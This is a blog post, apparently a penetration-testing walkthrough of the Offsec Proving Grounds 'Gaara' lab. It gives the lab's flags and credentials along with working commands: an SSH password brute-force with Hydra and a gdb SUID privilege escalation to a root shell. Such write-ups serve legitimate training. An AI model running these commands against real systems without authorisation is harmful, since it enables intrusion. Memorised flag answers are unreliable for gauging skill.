---
layout: post
title: "Offsec Proving Grounds - Gaara Walkthrough"
subtitle: "Easy Difficulty"
date: 2026-11-15
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, steganography, steghide, stegseek, hydra]
img: ""
image_viewer_on: false
image_lazy_loader_on: false
---

IP: 192.168.131.142
Kali: 192.168.45.188

local.txt flag: 8d51fafb1bc2954c06ed76304e9bff6c
proof.txt flag: 4d414597c9bbed13f42652a6dc07aeb0

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| Passphrase hidden in web page text | HTTP (port 80) | Steghide extraction hint |
| Steganography in gaara.jpg | HTTP | base58-encoded credential hint |
| Weak SSH password | SSH (port 22) | Shell as gaara |
| GDB SUID binary | Local | root via GTFOBins |

## Findings

**Attack chain:**

1. Nmap → ports 22 (SSH), 80 (HTTP/Apache)
2. Web enumeration → `/Kazekage`, `/iamGaara` pages found
3. Hidden string `f1MgN9mTf9SNbzRygcU` embedded in `/iamGaara` page text
4. `steghide extract -sf gaara.jpg -p f1MgN9mTf9SNbzRygcU` → extracted file decodes from base58 → `gaara:ismyname` (not the real password)
5. Hydra SSH brute-force → `gaara:iloveyou2`
6. SSH as gaara → linPEAS → `/usr/bin/gdb` SUID (rwsr-sr-x root root)
7. GDB GTFOBins → `python os.setuid(0)` → `!/bin/sh` → root

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 7.9p1 Debian |
| 80 | HTTP | Apache 2.4.38 (Debian) |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

---

## Enumeration

### Web

Main page served only `gaara.jpg`. Directory fuzzing found hidden pages:

```bash
gobuster dir -u http://192.168.131.142 -w /usr/share/wordlists/dirb/common.txt -x php,txt -t 5
```

Found: `/Kazekage`, `/iamGaara`, `/Temari`

The `/iamGaara` page contained a string hidden in the narrative text:

```
"provoking an enraged Gaara f1MgN9mTf9SNbzRygcU into breaking Lee's arm"
```

### Steganography

```bash
wget http://192.168.131.142/gaara.jpg
steghide extract -sf gaara.jpg -p f1MgN9mTf9SNbzRygcU
# extracted file content (base58) → gaara:ismyname
```

The decoded creds (`gaara:ismyname`) did not work for SSH. Brute-forced instead:

```bash
hydra -l gaara -P /usr/share/wordlists/rockyou.txt ssh://192.168.131.142 -t 4
# gaara:iloveyou2
```

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| gaara | `iloveyou2` | Hydra SSH brute-force |

---

## Initial Foothold

```bash
ssh gaara@192.168.131.142
# password: iloveyou2
```

---

## Privilege Escalation

### GDB SUID → root (GTFOBins)

linPEAS flagged `/usr/bin/gdb` with SUID bit set (`-rwsr-sr-x root root`).

```bash
gdb -nx -ex 'python import os; os.setuid(0)' -ex '!/bin/sh' -ex quit
whoami  # root
```

```bash
hostname && whoami && cat /root/proof.txt && ip a
```
